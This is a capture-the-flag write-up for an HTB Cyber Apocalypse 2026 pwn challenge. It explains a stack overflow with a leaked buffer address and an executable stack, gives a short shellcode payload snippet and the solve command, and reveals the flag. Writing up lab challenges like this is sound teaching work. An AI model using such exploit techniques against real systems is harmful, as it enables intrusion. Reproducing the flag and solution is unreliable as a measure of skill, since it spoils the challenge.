---
title: "The Hinge Whisper — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Pwn"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{th3_h1ng3_wh1sp3r5_t0_th0s3_wh0_l1st3n_268c1992ce84ab60ea0c7e46373f6dc7}"
tags: [pwn, stack, shellcode, elf, nx-disabled]
lang: en
---

# The Hinge Whisper

> *The room shouldn't exist. No record in Crownspire's registry places a private library on this floor, no watch schedule accounts for the hour it takes to reach it, and that's exactly why Rin is standing in it now. In the far wall sits an old strongbox with a hatch built into its face, sealed the way a man seals something he never wants opened again.*

**TL;DR** — The binary leaks the address of a stack buffer and then reads too much data into that buffer. The ELF also marks the stack executable. That turns the challenge into a direct shellcode return: place `/bin/sh` shellcode in the leaked buffer, pad to the saved return address, overwrite RIP with the leak, and read `flag.txt`.

---

## 1. Recon / first contact

The archive held one 64-bit ELF, `the_hinge_whisper`. Strings immediately revealed the shape of the interaction:

```text
[+] The keyway sits at: %p
[+] Forge your latch-key:
```

The symbol table was intact and included `service_hatch`, so the binary did not require full decompilation to understand the dangerous path.

## 2. The vulnerability, de-lored

Disassembling the small function showed a 64-byte local buffer, followed by a read of `0x50` bytes:

```asm
sub rsp, 0x40
lea rax, [rbp-0x40]
mov edx, 0x50
call read
leave
ret
```

The offset to saved RIP is therefore `0x40 + 8 = 72` bytes. The program header also had `GNU_STACK flags=7`, so NX was disabled for the stack.

## 3. Approach & solution — returning into the leaked buffer

The exploit waits for the buffer leak, writes shellcode at the beginning of the buffer, pads with NOPs to 72 bytes, and overwrites the return address with the leaked pointer.

```js
const payload = Buffer.alloc(72, 0x90);
shellcode.copy(payload, 0);
sock.write(Buffer.concat([payload, p64(leak)]));
sock.write("cat flag.txt; exit\n");
```

No ROP chain was needed. The program gave us both a reliable landing address and an executable stack.

## 4. Getting the flag

```bash
node solve_hinge_whisper.js 154.57.164.66 32540
```

```
FLAG: HTB{th3_h1ng3_wh1sp3r5_t0_th0s3_wh0_l1st3n_268c1992ce84ab60ea0c7e46373f6dc7}
```

## Why it matters / defensive takeaways

A single pointer leak can collapse ASLR when the target also allows control-flow overwrite. Enforce NX, keep stack canaries enabled, avoid printing raw addresses, and bound reads to the actual destination size. Even in small utilities, those mitigations turn a one-shot shellcode exploit into a much harder problem.

---

> **By Shakir Mahmood** — HTB & Instagram: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)

*Part of a full HTB Cyber Apocalypse 2026 "The Salt Crown" write-up series.*
